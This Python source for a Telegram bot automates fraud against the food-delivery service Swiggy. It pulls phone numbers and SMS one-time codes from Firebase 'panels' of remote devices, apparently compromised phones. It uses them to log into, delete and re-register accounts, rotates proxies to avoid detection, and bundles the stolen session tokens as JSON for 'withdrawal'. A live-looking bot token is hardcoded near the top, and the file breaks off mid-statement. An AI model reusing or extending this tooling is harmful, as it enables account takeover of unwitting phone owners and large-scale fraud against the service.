#!/usr/bin/env python3
"""Swiggy Auto Bot v5 — Telegram UI + batch runner."""
from __future__ import annotations
import asyncio, io, json, logging, os, re, sys, time, warnings, zipfile
from typing import Any, Dict, List, Optional

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from telegram import (Update, ReplyKeyboardMarkup, KeyboardButton,
                      InlineKeyboardButton, InlineKeyboardMarkup)
from telegram.ext import (Application, CommandHandler, MessageHandler,
                          CallbackQueryHandler, ContextTypes, filters)

from core.helpers import (
    ADMIN_IDS, SIGNUP_NAME, SEND_CONCURRENCY, SMS_WAIT_TIMEOUT, PROGRESS_EDIT_EVERY,
    PROXY_LIST, FIREBASE_CONF_FILE, ADMIN_CHAT_FILE, USERS_FILE,
    DONE_PHONES, STALE_NUMBERS, active_sessions, _proxy_ctx,
    load_done_phones, store_session_txt, ready_json_files, take_json_files, wipe_store,
    _clean_phone, _short, _normalize_fb_url, canonical_session, session_json_text, _sticky_proxy,
    _collect_panels_from_text, fetch_clients, fetch_phone_from_messages, fetch_otp_from_firebase,
    request_otp, verify_otp, request_delete_otp, confirm_delete, signup_account, _ensure_token,
    load_stale, mark_stale,
    load_proxies_into_memory, proxy_add, proxy_remove, proxy_clear, proxy_list, mask_proxy,
)

warnings.filterwarnings("ignore", category=RuntimeWarning)

BOT_TOKEN = os.getenv("BOT_TOKEN", "8262366916:AAGlymh_GSCz0tgqcNykShLOjb8nskSnAfg").strip()
if not BOT_TOKEN:
    raise SystemExit("Set BOT_TOKEN")

logging.basicConfig(format="%(asctime)s  %(levelname)-8s  %(message)s", datefmt="%H:%M:%S", level=logging.INFO)
for noisy in ("httpx", "telegram", "aiohttp", "telegram.ext"):
    logging.getLogger(noisy).setLevel(logging.WARNING)
log = logging.getLogger("swiggy.bot")

MAX_MSG = 3800
batch_running = False
batch_stop_requested = False
batch_task: Optional[asyncio.Task] = None
batch_snapshot: Dict[str, Any] = {}
bot_users: Dict[int, Dict] = {}
_user_locks: Dict[int, asyncio.Lock] = {}
_locks_guard = asyncio.Lock()

async def get_user_lock(chat_id: int) -> asyncio.Lock:
    async with _locks_guard:
        if chat_id not in _user_locks:
            _user_locks[chat_id] = asyncio.Lock()
        return _user_locks[chat_id]

# ─── FIREBASE URLS ───
def load_firebase_urls() -> List[str]:
    if not os.path.isfile(FIREBASE_CONF_FILE): return []
    try:
        with open(FIREBASE_CONF_FILE) as f:
            data = json.load(f)
        urls = data.get("urls") or ([] if not data.get("url") else [data["url"]])
        out = []
        for u in urls:
            if not u: continue
            try: out.append(_normalize_fb_url(str(u)))
            except Exception:
                s = str(u).strip().rstrip("/")
                if s.endswith(".firebaseio"): s += ".com"
                out.append(s)
        seen, clean = set(), []
        for u in out:
            if u not in seen: seen.add(u); clean.append(u)
        return clean
    except Exception:
        return []

def save_firebase_urls(urls: List[str]) -> None:
    with open(FIREBASE_CONF_FILE, "w") as f:
        json.dump({"urls": [u.strip().rstrip("/") for u in urls]}, f, indent=2)

def add_firebase_url(url: str) -> List[str]:
    urls = load_firebase_urls()
    try: url = _normalize_fb_url(url)
    except Exception:
        url = url.strip().rstrip("/")
        if url.endswith(".firebaseio"): url += ".com"
    if url and url not in urls:
        urls.append(url); save_firebase_urls(urls)
    return urls

def clear_firebase_urls() -> None:
    save_firebase_urls([])

# ─── BOT USERS ───
def load_bot_users() -> None:
    global bot_users
    if not os.path.isfile(USERS_FILE): bot_users = {}; return
    try:
        with open(USERS_FILE) as f:
            raw = json.load(f)
        bot_users = {int(k): v for k, v in (raw or {}).items()}
    except Exception:
        bot_users = {}

def save_bot_users() -> None:
    try:
        with open(USERS_FILE, "w") as f:
            json.dump({str(k): v for k, v in bot_users.items()}, f, indent=2)
    except Exception as e:
        log.warning(f"save users: {e}")

def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS

def is_approved(uid: int) -> bool:
    if is_admin(uid): return True
    u = bot_users.get(uid) or {}
    if u.get("banned"): return False
    return bool(u.get("approved"))

def register_user(user) -> Dict:
    uid = int(user.id)
    rec = bot_users.get(uid) or {}
    rec.update({"name": (user.full_name or user.first_name or "Unknown")[:80],
                "username": (user.username or "")[:64],
                "joined_at": rec.get("joined_at") or time.time()})
    if is_admin(uid):
        rec["approved"] = True; rec["banned"] = False
    else:
        rec.setdefault("approved", False); rec.setdefault("banned", False)
    bot_users[uid] = rec
    save_bot_users()
    return rec

def save_admin_chat(chat_id: int) -> None:
    with open(ADMIN_CHAT_FILE, "w") as f:
        f.write(str(chat_id))

# ─── SEND HELPERS ───
async def _send_long_bot(bot, chat_id: int, text: str, parse_mode: str = "Markdown", reply_markup=None):
    kwargs = dict(parse_mode=parse_mode)
    if reply_markup is not None: kwargs["reply_markup"] = reply_markup
    if len(text) <= MAX_MSG:
        try: await bot.send_message(chat_id=chat_id, text=text, **kwargs)
        except Exception as e: log.warning(f"send: {e}")
        return
    buf, first = "", True
    for line in text.split("\n"):
        if len(buf) + len(line) + 1 > MAX_MSG:
            try:
                await bot.send_message(chat_id=chat_id, text=buf,
                    **(dict(parse_mode=parse_mode, reply_markup=reply_markup) if first and reply_markup is not None else dict(parse_mode=parse_mode)))
            except Exception as e: log.warning(f"send: {e}")
            first = False; buf = line
        else: buf = f"{buf}\n{line}" if buf else line
    if buf:
        try:
            await bot.send_message(chat_id=chat_id, text=buf,
                **(dict(parse_mode=parse_mode, reply_markup=reply_markup) if first and reply_markup is not None else dict(parse_mode=parse_mode)))
        except Exception as e: log.warning(f"send: {e}")

async def _send_long_msg(message, text: str, reply_markup=None):
    if len(text) <= MAX_MSG:
        await message.reply_text(text, parse_mode="Markdown", reply_markup=reply_markup); return
    buf = ""
    for line in text.split("\n"):
        if len(buf) + len(line) + 1 > MAX_MSG:
            await message.reply_text(buf, parse_mode="Markdown"); buf = line
        else: buf = (buf + "\n" + line) if buf else line
    if buf: await message.reply_text(buf, parse_mode="Markdown", reply_markup=reply_markup)

# ─── PROGRESS DASHBOARD ───
class Progress:
    def __init__(self, bot, chat_id: int):
        self.bot = bot; self.chat_id = chat_id
        self.message_id: Optional[int] = None
        self.last = 0.0; self.lock = asyncio.Lock()

    async def start(self, text: str):
        try:
            m = await self.bot.send_message(chat_id=self.chat_id, text=text)
            self.message_id = m.message_id
        except Exception as e: log.warning(f"progress start: {e}")

    async def update(self, text: str, force: bool = False):
        if not self.message_id: return
        if not force and time.monotonic() - self.last < PROGRESS_EDIT_EVERY: return
        async with self.lock:
            if not force and time.monotonic() - self.last < PROGRESS_EDIT_EVERY: return
            try:
                await self.bot.edit_message_text(chat_id=self.chat_id, message_id=self.message_id, text=text)
                self.last = time.monotonic()
            except Exception: pass

    async def finish(self, text: str):
        if not self.message_id:
            await _send_long_bot(self.bot, self.chat_id, text); return
        try:
            if len(text) <= MAX_MSG:
                await self.bot.edit_message_text(chat_id=self.chat_id, message_id=self.message_id, text=text, parse_mode="Markdown")
            else: await _send_long_bot(self.bot, self.chat_id, text)
        except Exception: await _send_long_bot(self.bot, self.chat_id, text)

# ─── CHECK → DELETE ───
async def check_and_delete_one(fb_url: str, client_id: str, phone: str, panel_idx: int) -> Dict:
    prefix = f"[P{panel_idx}] {phone}"
    _proxy_ctx.set(_sticky_proxy(phone) or "")
    result = {"mobile": phone, "status": "fail", "reason": "", "deleted": False, "session": None}
    if phone in STALE_NUMBERS:
        result["reason"] = "stale_blacklist"; log.info(f"{prefix} stale blacklist — skip"); return result
    try: sdata = await request_otp(phone)
    except Exception as exc: sdata = {"ok": False, "msg": str(exc)[:80]}
    if not sdata.get("ok"):
        err = sdata.get("msg", "?"); result["reason"] = f"send_fail: {err}"
        log.info(f"{prefix} send fail: {err}"); return result
    log.info(f"{prefix} login OTP sent, waiting Firebase...")
    trigger_ms = int(time.time() * 1000)
    otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, set())
    if not otp:
        result["reason"] = "no_otp"; log.info(f"{prefix} no OTP"); return result
    log.info(f"{prefix} OTP: {otp}")
    v = await verify_otp(sdata, otp)
    if not v.get("ok") or not (v.get("session") or {}).get("token"):
        err = v.get("msg", "verify_fail")
        if err in ("no_token", "stale_session"):
            result["reason"] = "stale_or_deleted"; mark_stale(phone)
            log.info(f"{prefix} stale/deleted — blacklist")
        else:
            result["reason"] = f"verify_fail: {err}"; log.info(f"{prefix} verify fail: {err}")
        return result
    session = v["session"]; session["_fb"] = fb_url
    log.info(f"{prefix} logged in uid={session.get('customerId') or session.get('userid')}")
    result["session"] = session
    d = await request_delete_otp(session)
    if not d.get("ok"):
        sc = d.get("statusCode")
        if sc == 999:
            result["reason"] = "stale_session"; mark_stale(phone); log.info(f"{prefix} session expired — blacklist")
        elif sc == 24:
            result["reason"] = "not_registered"; result["status"] = "success"; log.info(f"{prefix} not registered")
        else:
            result["reason"] = f"user_check_fail: sc={sc}"; log.info(f"{prefix} user_check fail: sc={sc}")
        return result
    log.info(f"{prefix} archive OTP triggered, waiting Firebase...")
    trigger_ms = int(time.time() * 1000)
    del_otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, {otp})
    if not del_otp:
        result["reason"] = "no_delete_otp"; log.info(f"{prefix} no delete OTP"); return result
    log.info(f"{prefix} delete OTP: {del_otp}")
    d2 = await confirm_delete(session, del_otp)
    if not d2.get("ok"):
        sc = d2.get("statusCode")
        if sc == 999: result["reason"] = "stale_session"; mark_stale(phone)
        else: result["reason"] = f"delete_fail: sc={sc}"
        log.info(f"{prefix} delete fail: sc={sc}"); return result
    result["deleted"] = True; result["status"] = "success"
    log.info(f"{prefix} DELETED (archived)")
    return result

# ─── SIGNUP ───
async def signup_one(fb_url: str, client_id: str, phone: str, panel_idx: int, was_deleted: bool = False) -> Dict:
    prefix = f"[S{panel_idx}] {phone}"
    _proxy_ctx.set(_sticky_proxy(phone) or "")
    result = {"mobile": phone, "status": "fail", "reason": "", "session": None}
    try: sdata = await request_otp(phone)
    except Exception as exc: sdata = {"ok": False, "msg": str(exc)[:80]}
    if not sdata.get("ok"):
        result["reason"] = f"send_fail: {sdata.get('msg')}"; log.info(f"{prefix} send fail"); return result
    log.info(f"{prefix} signup OTP sent, waiting Firebase...")
    trigger_ms = int(time.time() * 1000)
    otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, set())
    if not otp:
        result["reason"] = "no_otp"; log.info(f"{prefix} no OTP"); return result
    log.info(f"{prefix} OTP: {otp}")
    v = await verify_otp(sdata, otp, name=SIGNUP_NAME)
    if not v.get("ok") or not (v.get("session") or {}).get("token"):
        result["reason"] = f"verify_fail: {v.get('msg')}"; log.info(f"{prefix} verify fail"); return result
    session = v["session"]; session["_fb"] = fb_url
    log.info(f"{prefix} verified uid={session.get('customerId')}")
    log.info(f"{prefix} signup name='{SIGNUP_NAME}'")
    s = await signup_account(phone, SIGNUP_NAME, session)
    if not s.get("ok") and s.get("msg") == "ALREADY_EXIST":
        log.info(f"{prefix} 'already exist' → force delete retry")
        d = await request_delete_otp(session)
        if d.get("ok"):
            trigger_ms = int(time.time() * 1000)
            del_otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, {otp})
            if del_otp:
                d2 = await confirm_delete(session, del_otp)
                if d2.get("ok"):
                    log.info(f"{prefix} force delete OK — retry signup")
                    s = await signup_account(phone, SIGNUP_NAME, session)
    if not s.get("ok"):
        result["reason"] = str(s.get("msg"))[:120]
        log.info(f"{prefix} signup fail: {result['reason']}")
        if session.get("token"):
            _ensure_token(session); result["status"] = "partial"; result["session"] = session
        return result
    _ensure_token(session)
    log.info(f"{prefix} signup OK → uid={session.get('customerId')}")
    result["status"] = "success"; result["session"] = session
    return result

async def _push_json(bot, chat_id: int, phone: str, txt: str) -> str:
    path = store_session_txt(phone, txt)
    bio = io.BytesIO((phone + "\n" + txt.strip() + "\n").encode("utf-8"))
    bio.name = f"{phone}.txt"
    try:
        await bot.send_document(chat_id=chat_id, document=bio, filename=f"{phone}.txt", caption=f"✅ {phone}")
    except Exception as e:
        log.warning(f"send json {phone}: {e}")
    return path

# ─── PANEL DRIVER ───
async def process_panel(fb_url: str, panel_idx: int, total_panels: int, bot, chat_id: int) -> Dict[str, int]:
    counts = {"checked": 0, "deleted": 0, "signed_up": 0, "failed": 0, "stale": 0}
    clients = await fetch_clients(fb_url)
    if not clients:
        log.info(f"[panel {panel_idx}] no online devices"); return counts
    devs: List[Dict] = []
    for c in clients:
        phone = c.get("phone")
        if not phone or phone == "-": phone = await fetch_phone_from_messages(fb_url, c["id"])
        clean = _clean_phone(phone) if phone else None
        if clean: devs.append({"client_id": c["id"], "phone": clean, "fb_url": fb_url})
    if not devs:
        log.info(f"[panel {panel_idx}] no valid phones"); return counts
    sem = asyncio.Semaphore(max(1, SEND_CONCURRENCY))
    async def _check(dev):
        async with sem:
            try: return await check_and_delete_one(dev["fb_url"], dev["client_id"], dev["phone"], panel_idx)
            except Exception as exc:
                return {"mobile": dev["phone"], "status": "fail", "reason": f"exc:{str(exc)[:60]}", "deleted": False, "session": None}
    check_results = await asyncio.gather(*(_check(d) for d in devs))
    survivors = []
    for r in check_results:
        counts["checked"] += 1
        if r.get("reason") == "stale_blacklist": counts["stale"] += 1
        if r.get("status") == "success":
            if r.get("deleted"): counts["deleted"] += 1
            survivors.append(r)
        else: counts["failed"] += 1
    await _send_long_bot(bot, chat_id,
        f"📊 Panel {panel_idx}/{total_panels} check done\n"
        f"   checked: {counts['checked']} | deleted: {counts['deleted']} | fail: {counts['failed']}")
    if not survivors: return counts
    async def _signup(r):
        async with sem:
            try:
                cid = next((d["client_id"] for d in devs if d["phone"] == r["mobile"]), None)
                return await signup_one(fb_url, cid, r["mobile"], panel_idx, r.get("deleted", False))
            except Exception as exc:
                return {"mobile": r["mobile"], "status": "fail", "reason": f"exc:{str(exc)[:60]}", "session": None}
    signup_results = await asyncio.gather(*(_signup(r) for r in survivors))
    for sr in signup_results:
        if sr.get("status") in ("success", "partial"):
            counts["signed_up"] += 1
            sess = sr.get("session") or {}
            if sess:
                canon = canonical_session(sess)
                if not canon["mobile"]: canon["mobile"] = sr.get("mobile", "")
                active_sessions[canon["mobile"]] = canon
                txt = session_json_text(canon)
                try: await _push_json(bot, chat_id, canon["mobile"], txt)
                except Exception: pass
        else: counts["failed"] += 1
    return counts

# ─── BATCH RUNNER ───
async def run_batch(app: Application, chat_id: int):
    global batch_running, batch_stop_requested, batch_snapshot
    if not chat_id:
        batch_running = False; return
    batch_stop_requested = False
    load_done_phones(); load_stale()
    batch_snapshot = {"checked": 0, "deleted": 0, "signed_up": 0, "failed": 0, "stale": 0}
    progress: Optional[Progress] = None
    async def say(text: str, reply_markup=None):
        await _send_long_bot(app.bot, chat_id, text, reply_markup=reply_markup)
    try:
        fb_urls = load_firebase_urls()
        if not fb_urls:
            await say("❌ No Firebase set. Tap ➕ Add Firebase.", reply_markup=main_keyboard()); return
        progress = Progress(app.bot, chat_id)
        await progress.start("🔥 *FIREBASE LIVE*\n━━━━━━━━━━━━━━━━\n🔄 Starting…")
        for i, fb_url in enumerate(fb_urls, 1):
            if batch_stop_requested: break
            await progress.update(
                f"🔥 *FIREBASE LIVE*\n━━━━━━━━━━━━━━━━\n"
                f"📱 Panel {i}/{len(fb_urls)}\n"
                f"   checked: {batch_snapshot['checked']}\n"
                f"   deleted: {batch_snapshot['deleted']}\n"
                f"   signed_up: {batch_snapshot['signed_up']}\n"
                f"   failed: {batch_snapshot['failed']}\n"
                f"   stale: {batch_snapshot['stale']}", force=True)
            try: c = await process_panel(fb_url, i, len(fb_urls), app.bot, chat_id)
            except Exception as exc:
                log.exception(f"panel {i} crashed: {exc}"); c = {}
            for k in batch_snapshot: batch_snapshot[k] += int(c.get(k, 0) or 0)
        report = (
            ("🛑 *Batch stopped*" if batch_stop_requested else "🏁 *Batch complete*") + "\n\n"
            f"Checked  : {batch_snapshot['checked']}\n"
            f"Deleted  : {batch_snapshot['deleted']}\n"
            f"Signed up: {batch_snapshot['signed_up']}\n"
            f"Failed   : {batch_snapshot['failed']}\n"
            f"Stale    : {batch_snapshot['stale']}")
        if progress: await progress.finish(report)
        else: await say(report, reply_markup=main_keyboard())
    except asyncio.CancelledError:
        try:
            if progress: await progress.finish("🛑 Batch cancelled.")
        except Exception: pass
        raise
    except Exception as e:
        log.exception("batch error")
        try: await say(f"❌ Batch error: {e}", reply_markup=main_keyboard())
        except Exception: pass
    finally:
        batch_running = False; batch_stop_requested = False; batch_snapshot.clear()
        log.info("batch done")

# ─── UI ───
def main_keyboard(uid: int = 0) -> ReplyKeyboardMarkup:
    rows = [
        [KeyboardButton("🚀 Run Batch"), KeyboardButton("📊 Status")],
        [KeyboardButton("✍️ Manual")],
        [KeyboardButton("➕ Add Firebase"), KeyboardButton("📋 List Firebase")],
        [KeyboardButton("➖ Remove Firebase"), KeyboardButton("🌐 Proxies")],
        [KeyboardButton("📤 Withdraw"), KeyboardButton("🚪 Reset")],
    ]
    if uid and is_admin(uid): rows.append([KeyboardButton("🛠 Admin Panel")])
    return ReplyKeyboardMarkup(rows, resize_keyboard=True)

def running_keyboard() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup([[KeyboardButton("🛑 Stop Batch")], [KeyboardButton("📊 Status")]], resize_keyboard=True)

def admin_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("👥 Users", callback_data="adm:users:0")],
        [InlineKeyboardButton("✅ Approve UID", callback_data="adm:approve"),
         InlineKeyboardButton("🚫 Ban UID", callback_data="adm:ban")],
        [InlineKeyboardButton("✅ Unban UID", callback_data="adm:unban"),
         InlineKeyboardButton("⏳ Pending", callback_data="adm:pending:0")],
        [InlineKeyboardButton("🔥 Clear ALL Firebase", callback_data="adm:clear_fb")],
        [InlineKeyboardButton("◀️ Close", callback_data="adm:close")],
    ])

# ─── HANDLERS ───
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user; chat_id = update.effective_chat.id
    if is_admin(user.id): save_admin_chat(chat_id)
    rec = register_user(user)
    if rec.get("banned"):
        await update.message.reply_text("🚫 You are banned from this bot."); return
    if not is_approved(user.id):
        uname = f"@{user.username}" if user.username else "—"
        notice = (f"🆕 *New user request*\nName: *{rec.get('name')}*\n"
                  f"Username: {uname}\nUser ID: `{user.id}`\n\nApprove this user?")
        kb = InlineKeyboardMarkup([[InlineKeyboardButton("✅ Approve", callback_data=f"adm:ok:{user.id}"),
                                    InlineKeyboardButton("🚫 Ban", callback_data=f"adm:no:{user.id}")]])
        for aid in ADMIN_IDS:
            try: await context.bot.send_message(aid, notice, parse_mode="Markdown", reply_markup=kb)
            except Exception: pass
        await update.message.reply_text("⏳ *Access pending*\n\nYou can use the bot only after an *admin approves* your account.\nPlease wait…", parse_mode="Markdown")
        return
    urls = load_firebase_urls()
    fb_line = "\n".join(f"• `{_short(u)}`" for u in urls) if urls else "• _none_"
    await update.message.reply_text(
        f"🌙 *Swiggy Auto Bot v5 (Firebase Delete → Signup)*\n\n"
        f"*Firebases:* {len(urls)}\n{fb_line}\n"
        f"*Proxies:* {len(PROXY_LIST)}\n"
        f"*Signup name:* `{SIGNUP_NAME}`\n\n"
        f"*Firebase AUTO*\nAdd FB → Run Batch → login → delete → signup → JSON\n\n"
        f"*Manual*\nNumber → OTP → Instant JSON file",
        parse_mode="Markdown", reply_markup=main_keyboard(user.id))

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global batch_running, batch_task, batch_stop_requested
    text = (update.message.text or "").strip()
    chat_id = update.effective_chat.id
    uid = update.effective_user.id if update.effective_user else chat_id
    if not is_approved(uid) and text != "🛠 Admin Panel":
        if bot_users.get(uid, {}).get("banned"): await update.message.reply_text("🚫 You are banned.")
        else: await update.message.reply_text("⏳ Wait for admin approval. Send /start again later.")
        return
    if text == "🛠 Admin Panel":
        if not is_admin(uid): await update.message.reply_text("🚫 Admin only."); return
        pending = sum(1 for u in bot_users.values() if not u.get("approved") and not u.get("banned"))
        await update.message.reply_text(
            f"🛠 *Admin Panel*\nUsers: *{len(bot_users)}* · Pending: *{pending}*\n"
            f"Admins: `{', '.join(str(a) for a in sorted(ADMIN_IDS))}`",
            parse_mode="Markdown", reply_markup=admin_keyboard())
        return
    if text == "➕ Add Firebase":
        await update.message.reply_text("➕ Send Realtime DB URL(s) — space/newline separated.\nAny format works: `myproject`, `https://x.firebaseio.com`, region URLs, or sref links.", parse_mode="Markdown")
        context.user_data["awaiting_fb_add"] = True; return
    if text == "📋 List Firebase":
        urls = load_firebase_urls()
        if not urls: await update.message.reply_text("📋 None configured."); return
        lines = [f"📋 *{len(urls)} Firebase(s):*", ""] + [f"{i}. `{u}`" for i, u in enumerate(urls, 1)]
        await _send_long_msg(update.message, "\n".join(lines)); return
    if text == "➖ Remove Firebase":
        urls = load_firebase_urls()
        if not urls: await update.message.reply_text("❌ Nothing to remove."); return
        rows = [[InlineKeyboardButton(f"❌ {_short(u)}", callback_data=f"fb_del:{i}")] for i, u in enumerate(urls)]
        rows.append([InlineKeyboardButton("🗑 Remove ALL", callback_data="fb_del_all")])
        await update.message.reply_text("Pick to remove:", reply_markup=InlineKeyboardMarkup(rows)); return
    if text == "🌐 Proxies":
        plist = proxy_list()
        lines = [f"🌐 *Proxies:* {len(plist)}"]
        if plist:
            for i, p in enumerate(plist[:20], 1): lines.append(f"{i}. `{mask_proxy(p)}`")
            if len(plist) > 20: lines.append(f"… +{len(plist) - 20} more")
        else: lines.append("_None configured._")
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("➕ Add", callback_data="px:add"),
             InlineKeyboardButton("🗑 Remove", callback_data="px:rm")],
            [InlineKeyboardButton("🧹 Clear ALL", callback_data="px:clear")],
        ])
        await update.message.reply_text("\n".join(lines), parse_mode="Markdown", reply_markup=kb); return
    if text == "🛑 Stop Batch":
        if not batch_running and (batch_task is None or batch_task.done()):
            await update.message.reply_text("ℹ️ No batch is running.", reply_markup=main_keyboard(uid)); return
        batch_stop_requested = True
        if batch_task is not None and not batch_task.done(): batch_task.cancel()
        await update.message.reply_text("🛑 Batch stop ho gaya.", reply_markup=main_keyboard(uid)); return
    if text == "🚀 Run Batch":
        if batch_running:
            await update.message.reply_text("⏳ Batch already running. Tap *🛑 Stop Batch* to stop.",
                                            parse_mode="Markdown", reply_markup=running_keyboard()); return
        if not load_firebase_urls():
            await update.message.reply_text("❌ Add a Firebase first."); return
        batch_running = True; batch_stop_requested = False
        batch_task = asyncio.create_task(run_batch(context.application, chat_id))
        await update.message.reply_text("🚀 Firebase batch started…\nTap *🛑 Stop Batch* anytime to stop and get report.",
                                        parse_mode="Markdown", reply_markup=running_keyboard()); return
    if text == "✍️ Manual":
        context.user_data.clear(); context.user_data["manual"] = {"step": "phone"}
        await update.message.reply_text(
            "📱 **Step 1 of 2: Enter Mobile Number**\n━━━━━━━━━━━━━━━━━━━━━━\n"
            "Kripya apna **10-digit mobile number** yahan bhejein (jaise: `9876543210`):",
            parse_mode="Markdown"); return
    if text == "📊 Status":
        urls = load_firebase_urls()
        lines = ["📊 *Status*", f"Running : *{'Yes' if batch_running else 'No'}*",
                 f"FBs     : *{len(urls)}*", f"Sessions: *{len(active_sessions)}*",
                 f"Proxies : *{len(PROXY_LIST)}*", f"Stale   : *{len(STALE_NUMBERS)}*"]
        if active_sessions:
            lines.append(""); lines.append("✅ *Logged:*")
            for p in sorted(active_sessions.keys())[:20]: lines.append(f"• `{p}`")
        await _send_long_msg(update.message, "\n".join(lines), reply_markup=main_keyboard(chat_id)); return
    if text == "📤 Withdraw":
        stock = len(ready_json_files()); context.user_data["await_withdraw"] = True
        await update.message.reply_text(f"📦 Store ready: *{stock}* JSON\nKitne withdraw karne hain? Number bhejo.\n/cancel",
                                        parse_mode="Markdown", reply_markup=main_keyboard(chat_id)); return
    if text == "🚪 Reset":
        if batch_task is not None and not batch_task.done():
            batch_stop_requested = True; batch_task.cancel()
        batch_running = False; context.user_data.clear(); wiped = wipe_store()
        await update.message.reply_text(
            "✅ *Reset done*\n" f"Used numbers: `{wiped['numbers']}`\n"
            f"Ready JSON: `{wiped['ready']}`\n" f"Withdrawn JSON: `{wiped['withdrawn']}`\n"
            "Sab delete. Numbers dubara use ho sakte hain.",
            parse_mode="Markdown", reply_markup=main_keyboard(chat_id)); return

async def free_text_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    txt = (update.message.text or "").strip()
    chat_id = update.effective_chat.id
    uid = update.effective_user.id if update.effective_user else chat_id
    if context.user_data.get("adm_action") and is_admin(uid):
        action = context.user_data.pop("adm_action")
        if txt.lower() in ("/cancel", "cancel"):
            await update.message.reply_text("Cancelled.", reply_markup=main_keyboard(uid)); return
        try: target = int(re.sub(r"\D", "", txt))
        except ValueError: await update.message.reply_text("❌ Invalid user id."); return
        rec = bot_users.get(target) or {"name": "Unknown", "username": "", "joined_at": time.time()}
        if action == "approve":
            rec["approved"] = True; rec["banned"] = False; bot_users[target] = rec; save_bot_users()
            await update.message.reply_text(f"✅ Approved `{target}`", parse_mode="Markdown", reply_markup=main_keyboard(uid))
            try: await context.bot.send_message(target, "✅ Approved! Send /start")
            except Exception: pass
        elif action == "ban":
            rec["banned"] = True; rec["approved"] = False; bot_users[target] = rec; save_bot_users()
            await update.message.reply_text(f"🚫 Banned `{target}`", parse_mode="Markdown", reply_markup=main_keyboard(uid))
        elif action == "unban":
            rec["banned"] = False; bot_users[target] = rec; save_bot_users()
            await update.message.reply_text(f"✅ Unbanned `{target}`", parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return
    if not is_approved(uid):
        await update.message.reply_text("⏳ Wait for admin approval. Send /start"); return
    if context.user_data.get("awaiting_proxy_add") and is_admin(uid):
        if txt.lower() in ("/cancel", "cancel"):
            context.user_data.pop("awaiting_proxy_add", None)
            await update.message.reply_text("Cancelled.", reply_markup=main_keyboard(uid)); return
        added, errors = [], []
        for line in txt.splitlines():
            line = line.strip()
            if not line: continue
            ok, msg = proxy_add(line)
            (added if ok else errors).append(msg if ok else f"{line[:40]}: {msg}")
        context.user_data.pop("awaiting_proxy_add", None); plist = proxy_list()
        body = []
        if added:
            body.append(f"✅ *Added {len(added)}:*"); body += [f"• `{mask_proxy(a)}`" for a in added]
        if errors:
            body.append(f"\n❌ *Skipped {len(errors)}:*"); body += [f"• {e}" for e in errors]
        body.append(f"\n🌐 Total proxies: *{len(plist)}*")
        await _send_long_msg(update.message, "\n".join(body), reply_markup=main_keyboard(uid)); return
    if context.user_data.get("await_withdraw"):
        if txt.lower() in ("/cancel", "cancel"):
            context.user_data.pop("await_withdraw", None)
            await update.message.reply_text("Cancelled.", reply_markup=main_keyboard(uid)); return
        digits = re.sub(r"\D", "", txt); stock = len(ready_json_files())
        if not digits: await update.message.reply_text(f"Number bhejo. Stock {stock}."); return
        qty = int(digits)
        if qty < 1 or qty > stock: await update.message.reply_text(f"Stock {stock}. 1 se {stock} tak bhejo."); return
        context.user_data.pop("await_withdraw", None); files = take_json_files(qty)
        bio = io.BytesIO()
        with zipfile.ZipFile(bio, "w", zipfile.ZIP_DEFLATED) as zf:
            for path in files: zf.write(path, arcname=os.path.basename(path))
        bio.seek(0); bio.name = f"swiggy_{qty}.zip"
        await update.message.reply_document(document=bio, filename=bio.name,
                                            caption=f"Withdrew {qty}. Left {len(ready_json_files())}."); return
    if context.user_data.get("awaiting_fb_add"):
        context.user_data["awaiting_fb_add"] = False
        added, errors = [], []
        for pl in _collect_panels_from_text(txt):
            try: add_firebase_url(pl); added.append(_normalize_fb_url(pl))
            except Exception: pass
        if not added:
            for c in re.split(r"[\s,]+", txt):
                c = c.strip()
                if not c: continue
                try:
                    url = _normalize_fb_url(c); add_firebase_url(url); added.append(url)
                except ValueError as e: errors.append(f"{c}: {e}")
        msg = []
        if added:
            msg.append("✅ *Added:*"); msg += [f"• `{_short(u)}`" for u in added]
        if errors:
            msg.append("\n❌ *Skipped:*"); msg += [f"• {e}" for e in errors]
        total_urls = load_firebase_urls()
        msg.append(f"\n🔥 Total saved: *{len(total_urls)}*")
        await _send_long_msg(update.message, "\n".join(msg), reply_markup=main_keyboard(chat_id)); return
    manual = context.user_data.get("manual")
    if manual:
        step = manual.get("step")
        if step == "phone":
            phone = _clean_phone(txt)
            if not phone:
                await update.message.reply_text("❌ **Invalid Number!** Kripya theek 10 अंकों ka mobile number bhejein:", parse_mode="Markdown"); return
            status_msg = await update.message.reply_text(f"⏳ Requesting OTP for `{phone}`...", parse_mode="Markdown")
            res = await request_otp(phone)
            if not res.get("ok"):
                await status_msg.edit_text(f"❌ **OTP Send Failed:** {res.get('msg')}", parse_mode="Markdown")
                context.user_data.pop("manual", None); return
            manual["phone"] = phone; manual["pending"] = res; manual["step"] = "login_otp"
            context.user_data["manual"] = manual
            await status_msg.edit_text(f"✅ **OTP Sent Successfully!** 🚀\n📱 Number: `{phone}`\n\n💬 Kripya ab apna **OTP code** yahan enter karein:", parse_mode="Markdown"); return
        if step == "login_otp":
            otp = re.sub(r"\D", "", txt)
            if not (4 <= len(otp) <= 8):
                await update.message.reply_text("❌ Valid OTP bhejo."); return
            pending = manual.get("pending") or {}; phone = manual.get("phone") or ""
            status_msg = await update.message.reply_text("⏳ Verifying OTP with Swiggy server...")
            res = await verify_otp(pending, otp, name=SIGNUP_NAME)
            if not res.get("ok"):
                await status_msg.edit_text(f"❌ **Verification Failed:** {res.get('msg')}", parse_mode="Markdown")
                context.user_data.pop("manual", None); return
            session = res["session"]; _ensure_token(session); txt_json = session_json_text(session)
            await _push_json(context.bot, chat_id, phone, txt_json)
            await status_msg.edit_text(
